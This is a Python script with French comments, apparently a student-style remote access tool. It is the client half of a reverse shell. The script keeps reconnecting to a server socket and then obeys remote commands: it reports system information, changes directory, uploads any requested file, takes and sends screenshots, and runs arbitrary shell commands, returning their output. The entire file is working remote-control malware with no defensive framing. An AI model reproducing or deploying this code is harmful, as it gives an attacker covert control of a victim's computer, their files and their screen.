from PIL import ImageGrab
import subprocess
import platform
import socket
import time
import os

HOST_IP = "127.0.0.1"
HOST_PORT = 32000
MAX_DATA_SIZE = 1024000

# Partie Connexion
print("Connexion au serveur", HOST_IP, ", Port :", HOST_PORT, "en cours...")
while True :
    try :
        s = socket.socket()
        s.connect((HOST_IP, HOST_PORT))
    except :
        print("Erreur, impossible de se connecter au serveur. \n" "Reconnexion...")
        time.sleep(3)
    else :
        print("Connexion réussi !!")
        break

# Partie Utilisation
while True :
    cmd_recue = s.recv(MAX_DATA_SIZE)
    cmd_recue_split = cmd_recue.decode().split(" ")
    if cmd_recue.decode() == "exit" :
        break
    if cmd_recue.decode() == "info" :
        résultat = platform.platform() + " : " + os.getcwd()
    # Pour pouvoir changer de répertoire
    elif len(cmd_recue_split) == 2 and cmd_recue_split[0] == "cd" :
        try :
            os.chdir(cmd_recue_split[1])
        except :
            résultat = "Répertoire invalide"
        résultat = " "
    elif cmd_recue_split[0] == "dl" :
        try :
            file = open(" ".join(cmd_recue_split[1:]), "rb")
        except :
            résultat = " "
        else :
            résultat = file.read()
            file.close()
            s.send(résultat)
            continue
    elif cmd_recue_split[0] == "capture":
        capture = ImageGrab.grab()
        capture.save(cmd_recue_split[1] + ".png", "PNG")
        file = open(cmd_recue_split[1] + ".png", "rb")
        résultat = file.read()
        file.close()
        os.remove(cmd_recue_split[1] + ".png")
        s.send(résultat)
        continue
    else :
        cmd_envoyé = subprocess.run(cmd_recue.decode(), shell=True, capture_output=True, universal_newlines=True)
        résultat = cmd_envoyé.stdout + cmd_envoyé.stderr
    s.send(résultat.encode())



s.close()